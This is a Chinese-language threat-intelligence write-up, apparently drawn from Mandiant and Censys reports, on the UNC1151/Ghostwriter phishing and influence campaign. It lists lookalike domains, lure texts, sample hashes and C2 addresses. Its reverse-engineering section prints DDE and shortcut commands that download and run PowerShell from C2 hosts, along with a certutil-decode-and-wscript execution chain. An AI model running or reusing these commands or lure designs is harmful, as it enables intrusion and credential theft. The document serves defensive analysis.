# [APT] UNC1151 Ghostwriter 定向邮箱与社媒凭证钓鱼认知行动

* **攻击类型**：国家级关联 APT 定向凭证收割（Credential Harvesting）与恶意文档鱼叉式网络钓鱼（Spear Phishing），结合社交媒体账号接管与网络赋能影响力行动（Cyber-enabled Influence Operations）
* **活跃时间与地区**：2016 年 7 月 – 2021 年 3 月（UNC1151 入侵与凭证收割活动至少自 2017 年起活跃，Ghostwriter 行动最早追溯至 2016 年 7 月，2020 年 7 月公开披露后至 2021 年 4 月又新识别超 20 起行动；2021 年初扩展至德国） · 波兰、立陶宛、拉脱维亚、乌克兰、白俄罗斯、德国、爱尔兰、爱沙尼亚、匈牙利、瑞士、哥伦比亚、科威特、法国等（重点聚焦波兰、立陶宛、拉脱维亚、乌克兰及德国） · 2016–2021 年间累计关联超过 30 起 Ghostwriter 影响力行动；自 2017 年起已针对**数千个（thousands of）**个人及企业邮箱账号开展定制钓鱼；2020 年 10 月 – 2021 年 1 月波及波兰执政右翼联盟（United Right）5 起核心政要社媒劫持；2021 年 2 月单被控账号（Jakub Marciniak）至少发布 35 条扩散推文；至少 13 封通过 Gophish 发送至欧美媒体机构的邮件与既定 Ghostwriter 行动完全对应
* **涉事软件与样本**：
  * **涉事威胁组织与投递工具**：UNC1151；Gophish 开源钓鱼框架、SMTP2GO 合法邮件中继服务、MailChimp（`gallery.mailchimp[.]com` / `fashionhouse.us17.list-manage[.]com`）、Web-bug 追踪链接（`https://mail.secured-auth[.]cf/track?rid=3DsWVkk7K`）
  * **高仿凭证收割域名与目标机构**：
    * 通用及区域网页邮箱：Inbox.lt / Inbox.lv（`account-inbox[.]online`、`verify.account-inbox[.]online`、`accounts-inbox[.]ml`、`passport.inbox.lt.accounts-inbox[.]ml`、`passport.inbox.lv.accounts-inbox[.]ml`）、GMX（`net-account[.]online`、`gmx.net-account[.]online`）、UKR.net（`net-account[.]space`、`accounts-support.net-account[.]space`、`accounts-ukr.net-account[.]space`、`accounts-verification.net-account[.]space`、`net-verification[.]online`、`accounts-ukr.net-verification[.]online`、`acounts.net-verification[.]online`）、Mail.ru（`net-accounts-mail[.]ru`、`e.mail.ru.net-accounts-mail[.]ru`）、Yandex（`ru-passport[.]online`、`net.ru-passport[.]online`、`yandex.ru-passport[.]online`、`passport-yandex[.]ru`、`mail.passport-yandex[.]ru`、`api.passport-yandex[.]ru`）、Interia.pl（`interia-pl[.]site`、`poczta.interia-pl[.]site`、`interia-pl[.]website`）、Onet.pl（`onet-pl[.]online`、`konto.onet-pl[.]online`）、Meta.ua / I.ua（`meta-ua[.]online`、`webmail.meta-ua[.]online`、`ua-passport[.]online`、`i.ua-passport[.]online`）、通用验证域（`inbox-admin[.]site`、`login-inbox[.]online`、`login-mail[.]online`、`verify.login-mail[.]online`、`login-verify[.]online`、`webmail.login-verify[.]online`、`logowanie-pl[.]site`、`net-support[.]site`、`potwierdzenia.net-support[.]site`、`net-verify[.]site`、`net-verify[.]website`、`no-replay-notification[.]ga`、`account.no-replay-notification[.]ga`、`ua-agreements[.]online`、`verify-ua[.]online`、`verify-ua[.]site`）
    * 主流科技/电信平台：Facebook / Google / Microsoft（`com-account[.]website`、`accounts-support.com-account[.]website`、`facebook.com-account[.]website`、`google.com-account[.]website`、`microsoft.com-account[.]website`、`google-com[.]online` 含 `content/csp/drive/fc/fonts` 子域）、Deutsche Telekom（`accounts-telekom[.]online`、`credentials-telekom[.]online`、`verify.credentials-telekom[.]online`、`login-telekom[.]online`、`verify.login-telekom[.]online`、`signin-telekom[.]online`、`verify.signin-telekom[.]online`）
    * 军政、国防与邮政：波兰军方（`ron-mil-pl[.]site`、`poczta.ron-mil-pl[.]site`、`ron-mil-pl[.]space`、`poczta.ron-mil-pl[.]space`、`dc-f87c0aa063b8.ron-mil-pl[.]space`）、乌克兰军方（`ua-login[.]site`、`postmilgov.ua-login[.]site`）、乌克兰国防工业集团 Ukroboronprom（`ukroboronprom-com[.]site`、`idsso.ukroboronprom-com[.]site`、`ukroboronprom[.]online` 含 `shpsale`/`vilni-ludi`/`zashita` 子域）、波兰邮政（`wp-agreements[.]online`、`poczta.wp-agreements[.]online`、`wp-pl-potwierdz-dostep[.]site`、`poczta.wp-pl-potwierdz-dostep[.]site`、`wp-pl[.]eu` 含 `potwierdzenie`/`poczta`/`bezpieczenstwo` 子域）；另仿冒 Echo Dnia、Tvp.pl、Delfi、Lrytas、法国国防信息与通信代表团、科威特军队、匈牙利政府、波兰 Krosno 市政厅、Multinet24、记者 Lily Hyde、Debica TV、Orange
  * **恶意家族、样本（MD5）与 C2**：
    * `RADIOSTAR`（PowerShell 后门）：`Press release_18_01_2018.doc`（MD5: `6bd52a05e1eb703d34b6bcb7f05673a4`）、`News.03.doc`（MD5: `842ee5e1e7b50b6e4916c177ace9debc`）、`%TEMP%\h8.jse`（MD5: `4f0ab867a2abdec6957b5a0a0f9cde53`）、`%TEMP%\splwow64.ps1`（MD5: `d100fe44b46a8706be28ecaec19de63a`）、`%TEMP%\splwow64.ps1.vbs`（MD5: `50f192dd5ed9cef64b3c4c03ac0de67d`、`9a2de44916c0f37396eead505508284b`）、`%TEMP%\splwow32.ps1`（MD5: `96ea8602c7b268311c6a0b409757d803`）；C2 `88.99.132[.]118`（`:1985`）
    * `VIDEOKILLER`（.NET 后门，伪装为 `conhost.exe`）：`gift4.03.doc`（MD5: `3e5b26a5a8e996d5e95339ee3a487a5a`）、`giftForYou.lnk`（MD5: `0faf36548b8396851368c532ad4ac348`）、`%TEMP%\win.exe`（MD5: `36c81100c86a491e628105884bdfeab8`）、`%TEMP%\conhost.exe`（MD5: `90adaadf02f2e1a90bdae790de7d565f`）；C2 `88.99.104[.]179`（`:1985`）
    * `HALFSHELL`（.NET 后门）：`Коронавірусна інфекція COVID-19.rar`（MD5: `53b31f65bb6ced61c5bafa8e4c98e9e8`）、`Коронавірусна інфекція COVID-19.doc`（MD5: `74572fba26f5e988b297ec5ea5c8ac1c`）、`\Users\Administrator\conhost.exe`（MD5: `0acecad57c4015e14d9b3bb02b433d3e`）；C2 `cloud-security.ggpht[.]ml`
    * `SOCIS` 宏文档活动（VBS 后门）：`Prezent_UA_2k_berezen_PRESS.ppsx`（MD5: `cafb6b5795c26376289832cffc3aee94`）、`wj5yuxmp.hmf`（MD5: `d6b2485e037d3d177de82102f30860d8`）、`tmp4E07.tmp`（MD5: `7fbd127ba2f973c22594a28583736c6c`）、`NTUSR.DAT`（MD5: `1f4add4a2386b8d47aa8a909c2b16d69`）；C2 `socis[.]cf`、`tk99[.]gq`；运营服务器 IP `94.103.82.136`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：目标侦察与双轨钓鱼投递

* **行为序列与强迫交互**：
  1. 自 2017 年起，UNC1151 持续面向波兰、乌克兰及波罗的海国家政府、军方、媒体机构与记者、活动人士及白俄罗斯反对派博主发送定制鱼叉式钓鱼邮件，并于 2021 年初将凭证窃取范围扩展至德国联邦及地方议会议员。
  2. 攻击者使用开源钓鱼框架 **Gophish** 组织发送任务，配合 **SMTP2GO** 合法邮件投递服务隐藏真实发送端 IP，并在部分行动中伪造发件人信封（如针对立陶宛媒体 `tv3.lt` 时误拼为 `noreplay@tv3.lt` 冒充 `noreply@tv3.lt`；2020 年 3 月 4 日针对乌克兰记者使用伪造的 `ukr.net` 地址；2019 年初针对乌克兰目标时从控制服务器 `94.103.82.136` 冒充民调机构 `socis@socis.kiev[.]ua`）。
  3. 邮件内嵌 Web-bug 追踪像素（如 `https://mail.secured-auth[.]cf/track?rid=3DsWVkk7K`）用于监测收件人打开行为，并根据目标场景分两条路径诱导：其一在邮件中附带仿冒目标机构或常见邮箱服务的长子域名登录核验链接；其二附带伪装为新闻稿、防疫通报、民调发布或“礼物”通知的恶意 Office 文档 / 压缩包（含借助 MailChimp 链接 `gallery.mailchimp[.]com` 重定向下载的 `News.03.doc`）。
* **真实诱骗原话 / 界面文案**：

> **【乌克兰新冠疫情钓鱼邮件主题与正文（2020 年 2 月 20 日冒充乌克兰卫生部）】**
> * 邮件主题：`"Короновірус в Україні підтверджено"`（乌克兰语：乌克兰确认存在冠状病毒）
> * 邮件正文（报告所附英文译文）：`"According to the data, currently in Ukraine there are 5 laboratory confirmed cases of covid-19 (Kyiv – 2, Lviv – 2, Kharkiv – 1). Temporary anti-epidemic commissions have been established and prepared in all oblasts regional plans for the prevention and spread of epidemic measures cases of covid-19 disease. More information on the coronavirus in the attachment. Report the threat to your family and colleagues. st. 41 Yaroslavska Str., Kyiv, 04071 +380 44 425 43 54 info@moz.gov.ua © Public Institution 'Public Health Center of the Ministry of Health of Ukraine'"`（据统计，目前乌克兰已有 5 例实验室确诊新冠肺炎病例（基辅 2 例、利沃夫 2 例、哈尔科夫 1 例）。各州已设立临时防疫委员会并制定疫情扩散防控区域方案。附件中有更多冠状病毒信息，请向您的家人和同事报告该威胁。）
>
> **【乌克兰 SOCIS 民调钓鱼邮件发件人与主题（2019 年初）】**
> * 发件人信封：`"socis@socis.kiev[.]ua"`
> * 邮件主题：`"ПРЕС-РЕЛІЗ ЗА РЕЗУЛЬТАТАМИ СОЦІОЛОГІЧНОГО ДОСЛІДЖЕННЯ «ПРЕЗИДЕНТСЬКІ ВИБОРИ 2019-БЕРЕЗЕНЬ»"`（乌克兰语：关于《2019 年 3 月总统大选》社会学调查结果的新闻稿）
>
> **【立陶宛防长绯闻行动伪造发件人（2018 年 1 月）】**
> * 发件人：`"noreplay@tv3.lt"`（试图拼写仿冒 `"noreply@tv3.lt"`）

#### 阶段 2：诱导跳转高仿门户或打开诱饵文档

* **行为序列与强迫交互**：
  1. **凭证钓鱼分支**：受害者点击邮件中的核验或安全通知链接后，浏览器跳转至 UNC1151 注册的仿冒域名页面。攻击者刻意采用“合法域名 + 第三方顶级域”的超长子域名构造（如 `passport.inbox.lt.accounts-inbox[.]ml`、`e.mail.ru.net-accounts-mail[.]ru`、`poczta.ron-mil-pl[.]site`、`postmilgov.ua-login[.]site`、`idsso.ukroboronprom-com[.]site`），在浏览器地址栏左侧营造合法机构或主流邮箱的视觉错觉。
  2. **恶意文档分支**：受害者点击 MailChimp 跳转链接或解压邮件附件（如 `Коронавірусна інфекція COVID-19.rar`），打开内含正常新闻文章或真实 SOCIS 新闻稿的诱饵文档（`Press release_18_01_2018.doc`、`News.03.doc`、`Prezent_UA_2k_berezen_PRESS.ppsx`、`gift4.03.doc`）。其中 `Press release_18_01_2018.doc` 内含指向已被入侵新闻站 `Tv3.lt` 上伪造报道的链接及复制粘贴的真实防长报道，降低受害者戒心。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（仿冒域与常规恶意载荷诱饵主题）】**
> * Mandiant 披露，UNC1151 凭证收割页面高度仿冒目标单位官网及主流/区域网页邮箱登录着陆页；而在投递恶意文档的行动中，除新冠疫情等热点诱饵外，还常使用“银行安全通知（bank safety notifications）”等常规事务主题，以及复制粘贴波兰新闻网站煽动性政治报道（`Polskie Radio` 通讯诱饵）降低戒心。

#### 阶段 3：端内密码框诱导与 Office 宏 / DDE / 快捷方式强迫交互

* **行为序列与强迫交互**：
  1. **高仿登录框凭证提交**：在浏览器加载的仿冒网页邮箱（Inbox.lt、Inbox.lv、Ukr.net、Mail.ru、Yandex、Interia.pl、Onet.pl、Outlook）、主流账号（Google、Facebook、Microsoft、Deutsche Telekom）或军政单点登录页（波兰军方、乌克兰军方、Ukroboronprom）中，受害者面对与原站高度一致的账号密码输入框，在“安全核验”或“账户确认”语境下手动输入电子邮箱/社交账号及口令。
  2. **Office 文档交互触发载荷**：
     * 在 **2018 年 `Press release_18_01_2018.doc` 与 `News.03.doc`** 中，文档通过隐藏数据域执行 `DDEAUTO` 动态数据交换指令；若未触发，隐藏域会显示俄语报错提示。
     * 在 **未知主题“礼物”活动 `gift4.03.doc`** 中，文档显示礼物图标并弹出提示窗口，诱导用户点击 `"OK"` 接收礼物；若用户双击礼物图标，文档即引导释放并提示打开内嵌的 `giftForYou.lnk` 快捷方式。
     * 在 **2020 年 2 月新冠诱饵 `Коронавірусна інфекція COVID-19.doc`** 与 **2019 年 `Prezent_UA_2k_berezen_PRESS.ppsx`** 中，文档正文直接提示用户点击“启用宏（Enable Macros）”以查看被隐藏的疫情或选举内容；启用后文档随即展示一份伪造的乌克兰疫情文章以掩人耳目。
* **真实诱骗原话 / 界面文案**：

> **【“礼物”诱饵文档交互弹窗（`gift4.03.doc`）】**
> * 弹窗提示（原文转述）：提示用户点击 `"OK"` 以领取礼物（`"prompts the user to click 'OK' to receive their gift"`）；双击礼物图像后弹出打开内嵌 `.lnk` 文件的提示框。
>
> **【新冠恶意文档启用宏诱导（`Коронавірусна інфекція COVID-19.doc`）】**
> * 文档正文提示（原文转述）：提示用户启用宏以查看疫情详细信息（`"The text of the document prompts the user to enable macros to see the information."`）。
>
> **【DDE 隐藏域错误提示】**
> * 隐藏域俄语文本：`"Ошибка! Раздел не указан."`（俄语：错误！未指定章节。）

#### 阶段 4：邮箱/社媒凭据收割与后门持久化控制

* **行为序列与强迫交互**：
  1. **电子邮件与社交账号连环接管**：一旦受害者在仿冒页提交邮箱密码，UNC1151 即接管目标个人或公务邮箱，进而通过邮箱密码重置或同源口令直接夺取受害者的 **Twitter、Facebook 与 Instagram** 官方或个人账号控制权（Mandiant 指出未发现上述社媒平台自身存在漏洞，凭据极可能源自受害者已失陷的邮箱账户）。
  2. **后门持久化与键盘记录（恶意文档分支）**：
     * `RADIOSTAR` 链条经 DDE 下载 `h8.jse`，写入注册表自启项 `HKLM\Software\Microsoft\Windows\CurrentVersion\Run\WinSystem`，并通过 `splwow64.ps1.vbs` 启动 `splwow64.ps1` 与 `splwow32.ps1` 后门，每 60 秒向 `88.99.132[.]118:1985` 轮询执行 XOR 编码的 PowerShell 指令。
     * `VIDEOKILLER` 链条通过 `win.exe` 释放伪装为 `conhost.exe` 的 .NET 后门至 `%TEMP%`，写入 `Run` 键实现持久化并支持文件读写与目录遍历。
     * `HALFSHELL` 链条释放 `\Users\Administrator\conhost.exe` 并修改控制台代码页为 UTF-8（`65001`），向 `cloud-security.ggpht[.]ml` 回传用户名、计算机名、网卡物理地址及运行路径 MD5，并可接收 `#klg start` 指令开启键盘记录。
     * `SOCIS` 链条通过 `certutil -decode` 解码释放 `NTUSR.DAT`（VBS 后门）并写入 `HKCU\...\Run` 持续回传系统信息至 `tk99[.]gq`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 5：劫持政要社媒与篡改网站实施认知影响力行动

* **行为序列与强迫交互**：
  1. **波兰执政联盟政要社媒连环劫持（2020 年 10 月 – 2021 年 1 月，5 起）**：攻击者直接利用接管的波兰右翼执政联盟（PiS 与 Porozumienie 党）议员及部长级官员官方社媒账号发布挑衅或丑闻内容，制造执政联盟内部分裂并激化社会对立：
     * **2020-10-29（波兰议员 Joanna Borowiak Twitter）**：发布抨击支持堕胎权女性抗议者的侮辱性推文。
     * **2020-11-19（波兰议员 Marcin Kamil Duszek Facebook）**：发布自己与一名女性的私密照片，配文称其为新任秘书。
     * **2020-12-15（波兰家庭与社会政策部长 Marlena Maląg Facebook）**：使用种族侮辱言辞辱骂反堕胎法女性抗议者。
     * **2021-01-12（波兰发展、劳动与技术部副部长 Iwona Michałek Twitter）**：发布声明宣称脱离 PiS 党，配发 PiS 领袖 Jarosław Kaczyński 入狱漫画。
     * **2021-01-18（波兰议员 Marek Suski Twitter 与地方政要 Ewa Szarzyńska Twitter/Instagram）**：多账号同步散布疑似 Szarzyńska 与一名副部长助理 Dobromir Szymański 的私密照片；两天后（1 月 20 日），多个一次性账号冒充波兰真实记者兼电台主持人 Jan Wróbel 在既往 Ghostwriter 站点发布英文伪造报道二次扩散。
  2. **北约议题混合协同传播（2020 年 10 月 22–26 日）**：攻击者篡改 10 月 22 日北约防长会议真实报道的标题并植入虚假段落，将其发布至此前已被入侵的新闻站 `Prawy.pl`、地方站 `ono24.info` 及卢布斯卡省 Wschowie 县政府官网 `wschowa.info`，随后动用被劫持的 Joanna Borowiak（Twitter）、Marcin Kamil Duszek（Facebook）和前议员 Andrzej Melak（Facebook）账号转发链接，渲染“北约正准备在波兰、拉脱维亚和立陶宛领土与俄开战”。
  3. **多点联动伪造“波兰军方丑闻”（2021 年 2 月 25–26 日）**：
     * 首先利用被劫持的波兰教育与科学部国务秘书 Włodzimierz Bernacki 的 Twitter 账号发文，指控某波兰女军官在交友站发布信息为高官提供“陪侍服务”，并附穿军装合影与私密照截图；
     * 紧接着入侵波兰众议院议长 Elżbieta Witek 官网（`elzbietawitek.pl`）发布引用 Bernacki 推文截图的伪造“官方回应”，同时入侵波兰周刊 `Tygodnik Solidarność`（`Tysol.pl`）刊登虚构报道串联前述两处伪造信源，指涉波兰总统 Andrzej Duda、立陶宛外长 Gabrielius Landsbergis 及美国高官；
     * 随后通过青年右翼成员 Jakub Marciniak 的疑似被控 Twitter 账号向波兰媒体和机构定向发布至少 35 条推文，附带 `elzbietawitek.pl` 链接及 AnonFiles 网盘私密照下载链接；
     * 同期以伪造立陶宛议员 `Aušrinė Norkienė` 官方邮箱地址的形式向立陶宛方面群发立陶宛语邮件扩散同一叙事。
* **真实诱骗原话 / 界面文案**：

> **【被劫持波兰政要账号发出的伪造帖文与推文原话（2020-10 至 2021-02）】**
> * Joanna Borowiak 账号（2020-10-29）：称支持堕胎权抗议者为 `"drug addicts-prostitutes and child killers"`（英文报道引述波兰语原词 `"narkomanki-prostytutki"`，意为“吸毒者-妓女与杀婴者”）。
> * Marcin Kamil Duszek 账号（2020-11-19）：称照片中女性为其新秘书，并声称 `"fellow Members [of parliament] will be jealous"`（议员同僚们会嫉妒的）。
> * Marlena Maląg 账号（2020-12-15）：使用种族侮辱言辞谴责女性抗议者，将其比作 `"brainless savages"`（无脑野蛮人）。
> * Iwona Michałek 账号（2021-01-12）：谴责 PiS 党是 `"murderers, thieves, and executioners"`（杀人犯、小偷和刽子手的政党）。
> * Włodzimierz Bernacki 账号等（2021-02-25）：指控一名波兰女军官为波兰总统、立陶宛外长及美国军方高官提供 `"escort services"`（陪侍服务）。

---


![阶段 3 实景（本机实拍）：关联本地样本 Zimbra ine.pt.htm 在脱机浏览器渲染的 Zimbra Web Client 登录界面](../../assets/samples/web/f138eca5b997_offline_browser.png)

![阶段 4a 实景（报告原图）：UNC1151 高仿 Google 钓鱼流程终页，显示俄语“账号验证已成功启动，24小时内接收后续通知”安抚文案（Censys / Resident.NGO）](../../assets/report_screenshots/p2_cred/censys-com-7d7950c50c_11af628d.png)

![阶段 4b 实景（报告原图）：Censys 测绘揭露的 UNC1151 真实后端主机 45.194.44.44（波兰华沙，开放 3001/3002 WebSocket 中继端口）](../../assets/report_screenshots/p2_cred/censys-com-7d7950c50c_423a4f20.png)


![阶段 1 实景（报告原图）：2017–2020 年 UNC1151 目标国家分布热力图，波兰、乌克兰、立陶宛、拉脱维亚为最高频目标](../../assets/report_screenshots/p2_cred/cloud-google-com-eea0909c83_b09036f7.png)

![阶段 4 实景（报告原图）：2016–2021 年 Ghostwriter 行动议题与目标国别时间线矩阵（涵盖内政干预、反北约与对白政策三大方向）](../../assets/report_screenshots/p2_cred/cloud-google-com-eea0909c83_275c4019.png)

### 真实样本静态逆向与代码对抗特征

1. **Word DDEAUTO 动态数据交换与二次 PowerShell 下载链（`Press release_18_01_2018.doc`、`News.03.doc`、`gift4.03.doc`）**：
   * 在隐藏数据域中嵌入 DDE 命令（`Press release` 与 `News.03` 指向 `88.99.132[.]118:1985/update/upgrade`；`gift4.03.doc` 指向 `88.99.104[.]179:1985/win_update/upgrade`）：
     ```text
     DDEAUTO "C:\Programs\Microsoft\Office\MSWord.exe\..\..\..\..\windows\system32\WindowsPowerShell\v1.0\powershell.exe -NoP -sta -NonI -W Hidden -c IEX ((New-Object System.Net.WebClient).DownloadString('http://88.99.132[.]118:1985/update/upgrade'))" # " "for security reasons" \* MERGEFORMAT
     ```
   * 二阶段从 C2 拉取 PowerShell 脚本落地并执行 `%TEMP%\h8.jse`，120 秒后自删除临时脚本：
     ```powershell
     $us = "http://88.99.132[.]118:1985/update/microsoft_corpjs"
     foreach($u in $us){Try{Write-Host $u; $f = "$env:temp\h8.jse"; Write-Host $f; $w = New-Object System.Net.WebClient; $w.DownloadFile($u, $f); Start-Process $f; Start-Sleep -seconds 120; Remove-Item $f; break}Catch{}}
     ```
   * `giftForYou.lnk` 快捷方式目标命令直接以隐藏窗口拉取远程脚本：
     ```text
     C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -NoP -sta -NonI -W Hidden IEX ((New-Object System.Net.WebClient).DownloadString('http://88.99.104[.]179:1985/win_update/upgrade'))
     ```
2. **持久化注册表与通信协议特征（RADIOSTAR / VIDEOKILLER）**：
   * `RADIOSTAR` 通过 `h8.jse` 与 `splwow64.ps1` 写入注册表自启键：`HKLM\Software\Microsoft\Windows\CurrentVersion\Run\WinSystem` -> `%TEMP%\splwow64.ps1.vbs`，每 60 秒携带固定 User-Agent 访问 C2；所有回传（`"executed"` / `"not executed"`）及下发载荷均采用单字节 **XOR 密钥 `65`** 编码，支持 `get-content`、`set-content`、`exit` 及默认命令执行。
   * `VIDEOKILLER`（`.NET` 程序集，经 `Eazfuscator` 混淆）释放后伪装为 `%TEMP%\conhost.exe`，设置注册表 `HKLM\Software\Microsoft\Windows\CurrentVersion\Run\` 指向自身，内部多数字符串经 Base64 编码（保留明文日志串 `"It's Ok"`），调用 `System.Net.WebClient` 的 `DownloadData`/`UploadString`/`DownloadString`/`UploadData`/`DownloadFile` 方法，同样使用 **XOR 密钥 `65`** 加密通信，解析 `cd`、`set-content`、`get-content`、`start`、`dir -Force` 指令并回传 `<Prog Error>`、`Exec error` 或 `<Not Resolved>` 异常标记。
3. **HALFSHELL 与 SOCIS VBS 后门执行特征**：
   * `HALFSHELL` 在启用宏后执行命令行将控制台代码页改为 UTF-8：`REG ADD HKCU\Console\%SystemRoot^%_system32_cmd.exe /v CodePage /t REG_DWORD /d 65001 /f`，随后释放 `\Users\Administrator\conhost.exe` 并按格式 `<user name>;<computer name>;<Network Interface Physical Address>;<7 bytes of MD5 of path>` 在 Beacon 请求头中上报主机指纹，从 `cloud-security.ggpht[.]ml` 拉取 JSON 响应 `{<taskID>:"command":<base64 encoded command>}`，支持内置键盘记录控制指令 `#klg start` 与 `#klg stop`。
   * `SOCIS` 幻灯片文档（`Prezent_UA_2k_berezen_PRESS.ppsx`）内嵌宏下载含编码字符串的 XML（`wj5yuxmp.hmf`），写入 `tmp4E07.tmp` 后调用系统工具链解码并隐蔽执行 VBS 后门 `NTUSR.DAT`：
     ```cmd
     cmd /c certutil -decode C:\Users\k\AppData\Local\Temp\tmp4E07.tmp C:\Users\k\AppData\Local\Temp\NTUSR.DAT && timeout 10 && wscript.exe //B //E:vbs C:\Users\k\AppData\Local\Temp\NTUSR.DAT
     ```
     并写入持久化键值 `HKCU\Software\Microsoft\Windows\CurrentVersion\Run` -> `wscript.exe //B //E:vbs "C:\Users\k\NTUSR.DAT"`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Mandiant: Ghostwriter Update Report (PDF)](https://services.google.com/fh/files/misc/ghostwriter_update_report.pdf)
* [Censys: UNC1151 Phishing Email Targeting Belarusian Politician Points to Multi-National Campaign](https://censys.com/blog/unc1151-phishing-email-campaign)
* **真实下载样本**（关联同赛道 Webmail 离线钓鱼实样）：
* **SHA-256**：`f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd`（来源：MalwareBazaar，`https://bazaar.abuse.ch/sample/f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd/`）
* **本地样本总库归档路径**：
* 原始归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Zimbra-SmartForms-Phish_f138eca5b997_f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd.zip`
* 解包 HTML 载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Zimbra-SmartForms-Phish_f138eca5b9977d5a.htm`
* [UNC1151 Assessed with High Confidence to have Links to Belarus (Ghostwriter) | Google Cloud Mandiant](https://cloud.google.com/blog/topics/threat-intelligence/unc1151-linked-to-belarus-government)
